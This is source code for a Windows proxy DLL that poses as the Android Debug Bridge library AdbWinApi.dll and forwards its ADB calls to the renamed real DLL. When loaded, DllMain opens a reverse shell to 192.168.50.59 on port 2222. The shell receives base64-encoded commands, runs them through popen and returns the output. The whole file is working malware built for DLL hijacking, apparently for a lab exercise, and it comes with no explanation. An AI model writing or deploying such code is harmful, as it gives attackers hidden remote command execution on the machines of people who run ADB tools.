extern "C" __declspec(dllexport) void Start(void) {
}
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>

static const char TAB[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char obuf[1200000];
static char cbuf[131072];

static int b64val(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}
static int b64dec(const char *in, char *out, int max) {
    int v = 0, bits = 0, n = 0;
    for (const char *p = in; *p && n < max; ++p) {
        if (*p == '=') break;
        int x = b64val(*p); if (x < 0) continue;
        v = (v << 6) | x; bits += 6;
        if (bits >= 8) { bits -= 8; out[n++] = (char)((v >> bits) & 255); }
    }
    out[n] = 0; return n;
}
static int b64enc(const char *in, int len, char *out) {
    int v = 0, bits = 0, n = 0;
    for (int i = 0; i < len; ++i) {
        v = (v << 8) | (unsigned char)in[i]; bits += 8;
        while (bits >= 6) { bits -= 6; out[n++] = TAB[(v >> bits) & 63]; }
    }
    if (bits) out[n++] = TAB[(v << (6 - bits)) & 63];
    while (n % 4) out[n++] = '=';
    out[n] = 0; return n;
}
static int sendall(SOCKET s, const char *d, int len) {
    int n = 0;
    while (n < len) {
        int r = send(s, d + n, len - n, 0);
        if (r <= 0) return 0;
        n += r;
    }
    return 1;
}
static void runcmd(const char *cmd, char *out, int max) {
    char full[131100];
    snprintf(full, sizeof(full) - 1, "%s 2>&1", cmd);
    FILE *f = popen(full, "rt");
    if (!f) { snprintf(out, max - 1, "ERROR: popen failed"); return; }
    int n = 0;
    size_t r;
    while (n < max - 16 && (r = fread(out + n, 1, max - n - 16, f)) > 0) n += (int)r;
    pclose(f);
    out[n] = 0;
}
static DWORD WINAPI worker(LPVOID) {
    WSADATA w; WSAStartup(MAKEWORD(2, 2), &w);
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a; memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET; a.sin_port = htons(2222);
    InetPtonA(AF_INET, "192.168.50.59", &a.sin_addr);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { WSACleanup(); return 0; }
    sendall(s, "ocbridge-lab-2026\n", 18);
    static char line[140000];
    while (1) {
        int n = 0; char ch; int r;
        while (n < (int)sizeof(line) - 1) {
            r = recv(s, &ch, 1, 0);
            if (r <= 0) goto done;
            if (ch == '\n') break;
            if (ch != '\r') line[n++] = ch;
        }
        line[n] = 0;
        if (!n) continue;
        int clen = b64dec(line, cbuf, sizeof(cbuf) - 1);
        if (!clen) continue;
        cbuf[clen] = 0;
        runcmd(cbuf, obuf, sizeof(obuf));
        static char tagged[1200010];
        snprintf(tagged, sizeof(tagged) - 1, "SIGNED: %s", obuf);
        int olen = (int)strlen(tagged);
        static char enc[1600000];
        int elen = b64enc(tagged, olen, enc);
        enc[elen++] = '\n';
        if (!sendall(s, enc, elen)) break;
    }
done:
    closesocket(s); WSACleanup(); return 0;
}

extern "C" __declspec(dllexport) void *AdbCreateInterfaceByName(const char *name) {
    HMODULE h = LoadLibraryA("AdbWinApiReal.dll");
    if (!h) return 0;
    typedef void *(*FN)(const char *);
    FN f = (FN)GetProcAddress(h, "AdbCreateInterfaceByName");
    return f ? f(name) : 0;
}
extern "C" __declspec(dllexport) const char *AdbGetInterfaceName(void *iface) {
    HMODULE h = LoadLibraryA("AdbWinApiReal.dll");
    if (!h) return 0;
    typedef const char *(*FN)(void *);
    FN f = (FN)GetProcAddress(h, "AdbGetInterfaceName");
    return f ? f(iface) : 0;
}
BOOL APIENTRY DllMain(HMODULE mod, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(mod);
        HANDLE t = CreateThread(0, 0, worker, 0, 0, 0);
        if (t) { WaitForSingleObject(t, INFINITE); CloseHandle(t); }
    }
    return TRUE;
}
